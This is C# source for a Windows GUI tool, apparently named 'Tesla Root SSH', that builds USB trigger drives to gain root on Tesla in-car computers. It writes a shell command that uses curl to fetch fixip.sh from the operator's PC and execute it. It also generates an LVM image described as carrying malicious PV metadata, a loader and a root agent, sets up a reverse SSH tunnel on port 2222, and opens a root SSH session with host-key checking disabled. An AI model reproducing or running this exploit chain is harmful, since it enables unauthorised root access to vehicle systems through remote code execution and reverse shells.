using System;
using System.Collections.Generic;
using System.Drawing;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Windows.Forms;

namespace TeslaRootSSH;

internal static class PageHome
{
    private static readonly List<DiskInfo> disks = new();
    private static readonly List<(string name, string ip, string mac)> nics = new();
    private static readonly List<(string name, string ip, string mac)> allIps = new();
    private static System.Windows.Forms.Timer? statusTimer;

    public static Control Build()
    {
        var root = new Panel { Dock = DockStyle.Fill, BackColor = Ui.Bg, AutoScroll = true };
        int y = 16;
        void Add(Control c) => root.Controls.Add(c);

        var h1 = Ui.H1("Tesla 一键 Root + SSH 通道"); h1.Location = new Point(20, y); Add(h1); y += 38;
        var sub = Ui.Sub1("一键制作 U 盘触发盘、启动 HTTP + 反向 SSH；SSH 连通后自动读取车机配置表并生成可改开关。"); sub.Location = new Point(20, y); Add(sub); y += 32;

        // 权限提示条（写 U 盘需要管理员）
        if (!ServiceMgr.IsAdmin())
        {
            var bar = new Panel { Location = new Point(20, y), Size = new Size(1040, 34), BackColor = Color.FromArgb(90, 60, 20) };
            var warn = new Label
            {
                Text = "⚠ 当前不是管理员权限：写 U 盘会失败。点右侧按钮以管理员身份重启。",
                ForeColor = Color.FromArgb(255, 220, 150),
                AutoSize = false, Size = new Size(760, 34), Location = new Point(10, 8),
                TextAlign = ContentAlignment.MiddleLeft
            };
            var be = Ui.Btn("以管理员身份重启", 150); be.Location = new Point(880, 4);
            be.Click += (s, e) => { try { ServiceMgr.RelaunchElevated(); } catch (Exception ex) { MessageBox.Show("提权失败：" + ex.Message); } };
            bar.Controls.Add(warn); bar.Controls.Add(be);
            Add(bar); y += 44;
        }

        // 组1 电脑网络
        var g1 = Ui.Group("1. 电脑网络（车机必须和电脑在同一个 Wi-Fi）"); g1.Location = new Point(20, y); Add(g1); y += 26;
        var nl = Ui.Text("网卡"); nl.Location = new Point(24, y + 4); Add(nl);
        var nic = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 460, Location = new Point(70, y) }; Add(nic);
        var nr = Ui.Btn("刷新", 70); nr.Location = new Point(540, y); Add(nr);
        var ninfo = Ui.Sub1("电脑 IP：—    MAC：—    （自动尝试全部 IP）"); ninfo.Location = new Point(24, y + 34); Add(ninfo);
        void LoadNic()
        {
            nic.Items.Clear(); nics.Clear(); allIps.Clear();
            foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                string ip = "", mac = "";
                foreach (var ua in ni.GetIPProperties().UnicastAddresses)
                    if (ua.Address.AddressFamily == AddressFamily.InterNetwork) { ip = ua.Address.ToString(); break; }
                if (ip == "") continue;
                var ba = ni.GetPhysicalAddress().GetAddressBytes();
                mac = string.Join(":", Array.ConvertAll(ba, b => b.ToString("x2")));
                var t = (ni.Name, ip, mac);
                allIps.Add(t);
                if (!ip.StartsWith("169.254")) { nics.Add(t); nic.Items.Add($"{ni.Name} | {ip} | {mac}"); }
            }
            if (nic.Items.Count > 0) nic.SelectedIndex = 0;
        }
        void UpdNic() { if (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) { var n = nics[nic.SelectedIndex]; ninfo.Text = $"电脑 IP：{n.ip}    MAC：{n.mac}    （自动尝试全部 IP）"; } }
        nic.SelectedIndexChanged += (s, e) => UpdNic();
        nr.Click += (s, e) => { LoadNic(); UpdNic(); };
        LoadNic(); UpdNic();
        y += 70;

        // 组2 专用 U 盘
        var g2 = Ui.Group("2. 专用 U 盘（只写末尾 N-2 扇区，不会清空现有文件）"); g2.Location = new Point(20, y); Add(g2); y += 26;
        var dl = Ui.Text("U 盘"); dl.Location = new Point(24, y + 4); Add(dl);
        var disk = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 460, Location = new Point(70, y) }; Add(disk);
        var dr = Ui.Btn("刷新 U 盘", 84); dr.Location = new Point(540, y); Add(dr);
        var dinfo = Ui.Sub1("目标 LBA = —（总扇区 — - 2），只写末尾 512 字节，不会清空文件"); dinfo.Location = new Point(24, y + 34); Add(dinfo);
        var bChk = Ui.Btn("扇区检查", 84); bChk.Location = new Point(24, y + 60); Add(bChk);
        var bRes = Ui.Btn("恢复 U 盘原扇区", 120); bRes.Location = new Point(114, y + 60); Add(bRes);
        void LoadDisks()
        {
            disk.Items.Clear(); disks.Clear();
            foreach (var d in UsbDisk.List()) { disks.Add(d); disk.Items.Add(d.Label + (d.Removable ? "  [可移动]" : "")); }
            if (disk.Items.Count == 0) { disk.Items.Add("（未检测到物理磁盘）"); }
            else
            {
                // 优先选中可移动盘
                for (int i = 0; i < disks.Count; i++) if (disks[i].Removable) { disk.SelectedIndex = i; break; }
            }
            disk.SelectedIndex = 0;
        }
        void UpdDisk()
        {
            if (disk.SelectedIndex >= 0 && disk.SelectedIndex < disks.Count)
            {
                var d = disks[disk.SelectedIndex];
                string txt;
                if (UsbDisk.TryGeometry(d.Index, out long dl, out long bs, out long lba, out string gerr))
                    txt = $"目标 LBA = {lba}（设备 {dl / 512} 个 512B 块，扇区 {bs} 字节），只写末尾 512 字节，不会清空文件";
                else
                    txt = $"目标 LBA = {d.Lba}（WMI 总扇区 {d.Sectors} - 2，未能读取设备几何：{gerr}），只写末尾 512 字节，不会清空文件";
                dinfo.Text = txt;
            }
            else dinfo.Text = "目标 LBA = —（总扇区 — - 2），只写末尾 512 字节，不会清空文件";
        }
        disk.SelectedIndexChanged += (s, e) => UpdDisk();
        dr.Click += (s, e) => { LoadDisks(); UpdDisk(); };
        DiskInfo? SelDisk() => (disk.SelectedIndex >= 0 && disk.SelectedIndex < disks.Count) ? disks[disk.SelectedIndex] : null;
        LoadDisks(); UpdDisk();
        y += 100;

        // 组2b 300.12 LVM 触发盘（整盘 128 MiB，会清空 U 盘）
        var g2b = Ui.Group("2b. 300.12 车机：LVM 触发盘（整盘 128 MiB，会清空 U 盘）"); g2b.Location = new Point(20, y); Add(g2b); y += 26;
        var lvmSub = Ui.Sub1("2026.26.300.12 车机走 LVM 触发链（B_66030 恶意 PV 元数据 → LBA0 加载器 → LBA 131072 root 代理），"
                           + "与上面的 REMOVE_CMD 末扇区链是两条独立的路。整盘写入 128 MiB 镜像，会清空该 U 盘的原有文件（专用 U 盘，≥ 128 MiB）。");
        lvmSub.Location = new Point(24, y); lvmSub.MaximumSize = new Size(1040, 0); Add(lvmSub); y += 40;
        var bLvm = Ui.Primary("制作 300.12 LVM 触发盘（整盘写）", 240); bLvm.Location = new Point(24, y); Add(bLvm);
        var bLvmChk = Ui.Btn("LVM 盘检查", 110); bLvmChk.Location = new Point(274, y); Add(bLvmChk);
        var lvmInfo = Ui.Sub1("镜像里的 REV_HOSTS 用上面选中的网卡 IP（换 Wi-Fi 要重做）"); lvmInfo.Location = new Point(394, y + 7); Add(lvmInfo);
        y += 40;
        // 芯片：AMD(Ryzen) 与 Atom(Intel MCU2) 的 lvm2 堆布局不同 → 元数据里 pe 调参不同
        var lvmChipLbl = Ui.Sub1("车机芯片"); lvmChipLbl.Location = new Point(24, y + 7); Add(lvmChipLbl);
        var lvmChip = new ComboBox { DropDownStyle = ComboBoxStyle.DropDownList, Width = 170, Location = new Point(84, y) }; Add(lvmChip);
        lvmChip.Items.Add("AMD（Ryzen）");
        lvmChip.Items.Add("Atom（Intel MCU2）");
        lvmChip.SelectedIndex = 0;
        var lvmChipHint = Ui.Sub1("选错芯片 = pvscan 读完元数据就退出（不执行加载器）"); lvmChipHint.Location = new Point(264, y + 7); Add(lvmChipHint);
        y += 44;

        // 组3 一键操作
        var g3 = Ui.Group("3. 一键操作"); g3.Location = new Point(20, y); Add(g3); y += 26;
        var bMake = Ui.Primary("一键制作 U 盘并启动 SSH", 210); bMake.Location = new Point(24, y); Add(bMake);
        var bSsh = Ui.Btn("只启动 SSH 通道", 130); bSsh.Location = new Point(246, y); Add(bSsh);
        var bRoot = Ui.Btn("进入 Root SSH", 120); bRoot.Location = new Point(386, y); Add(bRoot);
        var bStat = Ui.Btn("检查状态", 96); bStat.Location = new Point(516, y); Add(bStat);
        var bDbg = Ui.Btn("调试日志", 110); bDbg.Location = new Point(620, y); Add(bDbg);
        y += 40;
        var bStop = Ui.Btn("停止后台服务", 110); bStop.Location = new Point(24, y); Add(bStop);
        var status = Ui.Sub1(StatusText()); status.Location = new Point(150, y + 7); Add(status);
        y += 42;
        var logLbl = Ui.Sub1("日志（若「车机隧道 2200」一直未连接，点上方「调试日志」看车机有没有来拉 fixip.sh / 有没有反连 2222）"); logLbl.Location = new Point(24, y); Add(logLbl); y += 20;
        var log = new TextBox
        {
            Multiline = true, ReadOnly = true, ScrollBars = ScrollBars.Vertical,
            Location = new Point(24, y), Width = 1040, Height = 200,
            BackColor = Color.FromArgb(20, 20, 22), ForeColor = Color.Gainsboro,
            Font = new Font("Consolas", 9F), BorderStyle = BorderStyle.FixedSingle
        }; Add(log);
        void Log(string t) => log.AppendText($"[{DateTime.Now:HH:mm:ss}] {t}\r\n");
        void LogDiag() { foreach (var ln in ServiceMgr.DiagSummary().Split('\n')) { var s = ln.TrimEnd('\r'); if (s.Trim().Length > 0) Log(s); } }
        y += 216;
        var usage = Ui.Sub1("用法：插好专用 U 盘 → 点「一键制作」→ 把 U 盘插到车机等 3~5 秒再拔掉 → 通道连通后自动读取配置。电脑和车机必须在同一个可互通的 Wi-Fi；换 Wi-Fi 后要重新制作一次 U 盘。"
                          + "300.12 车机：点 2b 区「制作 300.12 LVM 触发盘（整盘写）」（会清空 U 盘），插车机等 5~10 秒再拔。");
        usage.Location = new Point(20, y); usage.MaximumSize = new Size(1040, 0); Add(usage);

        void RefreshStatus() { status.Text = StatusText(); }
        bStat.Click += (s, e) => { RefreshStatus(); Log("状态：" + status.Text); LogDiag(); };
        bDbg.Click += (s, e) => DebugLog.Show(bDbg.FindForm()!);
        bSsh.Click += (s, e) =>
        {
            string sip = "", smac = "";
            if (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) { sip = nics[nic.SelectedIndex].ip; smac = nics[nic.SelectedIndex].mac; }
            ServiceMgr.Start(out var m, sip, smac); Log(m); LogDiag(); RefreshStatus();
        };
        bStop.Click += (s, e) => { ServiceMgr.Stop(); Log("已停止后台服务"); RefreshStatus(); };
        bMake.Click += (s, e) =>
        {
            var d = SelDisk();
            if (d == null) { Log("⚠️ 先选择 U 盘"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ 写盘需要管理员权限：请关闭程序，右键「以管理员身份运行」后再试。"); MessageBox.Show("写 U 盘需要管理员权限，请右键「以管理员身份运行」本程序。", "Tesla Root SSH"); return; }
            var ip = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].ip : "";
            var nmac = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].mac : "";
            if (ip == "") { Log("⚠️ 未探测到电脑 IP"); return; }
            ServiceMgr.Start(out var sm, ip, nmac); Log(sm); LogDiag();
            Log($"正在写 PhysicalDrive{d.Index}（LBA {d.Lba}），只写末 512 字节…");
            try
            {
                var cmd = BuildTrigger(ip);
                var r = UsbDisk.Write(d.Index, cmd);
                Log(r.Msg + (r.Ok ? "" : ""));
                if (r.Ok) MessageBox.Show("制作成功！只写末 512 字节，未清空 U 盘。\n插到车机 USB 口，等 3~5 秒再拔掉。", "Tesla Root SSH");
                UpdDisk();
            }
            catch (Exception ex) { Log("写盘异常：" + ex.Message); }
            RefreshStatus();
        };
        bChk.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("先选 U 盘"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ 检查扇区需管理员权限"); return; }
            var r = UsbDisk.Inspect(d.Index);
            Log($"扇区检查：{r.Msg}（LBA {r.Lba}，扇区 {r.BytesPerSector} 字节）");
            if (r.Sector != null) Log("  前 64 字节：" + BitConverter.ToString(r.Sector, 0, 64).Replace("-", " "));
        };
        bRes.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("先选 U 盘"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ 恢复需管理员权限"); return; }
            var r = UsbDisk.Restore(d.Index); Log(r.Msg);
        };
        bLvm.Click += (s, e) =>
        {
            var d = SelDisk();
            if (d == null) { Log("⚠️ 先选择 U 盘"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ 写盘需要管理员权限：请关闭程序，右键「以管理员身份运行」后再试。"); MessageBox.Show("写 U 盘需要管理员权限，请右键「以管理员身份运行」本程序。", "Tesla Root SSH"); return; }
            var ip = (nic.SelectedIndex >= 0 && nic.SelectedIndex < nics.Count) ? nics[nic.SelectedIndex].ip : "";
            if (ip == "") { Log("⚠️ 未探测到电脑 IP"); return; }
            var ok = MessageBox.Show($"将整盘写入 128 MiB 到 PhysicalDrive{d.Index}，会清空该 U 盘的全部原有数据。\n\n继续？", "Tesla Root SSH", MessageBoxButtons.OKCancel, MessageBoxIcon.Warning);
            if (ok != DialogResult.OK) { Log("已取消 LVM 写盘"); return; }
            Log($"正在生成 128 MiB LVM 镜像（REV_HOSTS={ip}）…");
            // REV_HOSTS：选中的网卡 IP 排最前，其次其他私有 IP（与 make_fixip 的合并顺序一致）
            var ips = new List<string> { ip };
            foreach (var n in nics) if (!ips.Contains(n.ip)) ips.Add(n.ip);
            var chipArg = lvmChip.SelectedIndex == 1 ? "atom" : "amd";
            var (rc, o) = Backend.RunPython("lvm_usb.py", $"--build --ips \"{string.Join(" ", ips)}\" --port 2222 --chip {chipArg}");
            if (rc != 0 || !o.Contains("\"ok\": true"))
            {
                Log("❌ 生成 LVM 镜像失败：" + o.Trim());
                return;
            }
            Log("镜像已生成，开始整盘写入…");
            try
            {
                var image = System.IO.File.ReadAllBytes(LvmDisk.ImagePath);
                var r = LvmDisk.Write(d.Index, image);
                Log(r.Msg);
                if (r.Ok) MessageBox.Show("制作成功！整盘写入 128 MiB LVM 镜像（会清空 U 盘）。\n插到车机 USB 口，等 5~10 秒再拔掉。", "Tesla Root SSH");
                UpdDisk();
            }
            catch (Exception ex) { Log("LVM 写盘异常：" + ex.Message); }
        };
        bLvmChk.Click += (s, e) =>
        {
            var d = SelDisk(); if (d == null) { Log("先选 U 盘"); return; }
            if (!ServiceMgr.IsAdmin()) { Log("⚠️ 检查 LVM 盘需管理员权限"); return; }
            var r = LvmDisk.Inspect(d.Index);
            Log($"LVM 盘检查：{r.Msg}");
        };
        bRoot.Click += (s, e) => OpenRootSsh(Log);

        statusTimer?.Stop();
        statusTimer = new System.Windows.Forms.Timer { Interval = 2000 };
        statusTimer.Tick += (s, e) => RefreshStatus();
        statusTimer.Start();

        return root;
    }

    private static string StatusText()
    {
        // 一次 netstat 取全端口（原来调三次 PortUp，每 2 秒开 3 个 cmd，还都只按子串判）
        var ps = ServiceMgr.ListeningPorts();
        bool h = ps.Contains(8000), s = ps.Contains(2222), t = ps.Contains(2200);
        return $"HTTP 8000：{(h ? "正常" : "未启动")}   |   反向 SSH 2222：{(s ? "正常" : "未启动")}   |   车机隧道 2200：{(t ? "已连通" : "未连接")}";
    }

    private static string BuildTrigger(string ip)
    {
        string ips = ip;
        return "/bin/sh -c 'for H in " + ips + "; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'";
    }

    private static void OpenRootSsh(Action<string> log)
    {
        var key = System.IO.Path.Combine(Backend.ScriptsDir, "ssh", "id_tesla");
        var cmd = $"ssh -i \"{key}\" -p 2200 -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL root@127.0.0.1";
        try
        {
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = "/k " + cmd,
                UseShellExecute = true
            });
            log("已打开 Root SSH 终端（先确保隧道已连通）");
        }
        catch (Exception ex) { log("打开 SSH 失败：" + ex.Message); }
    }
}
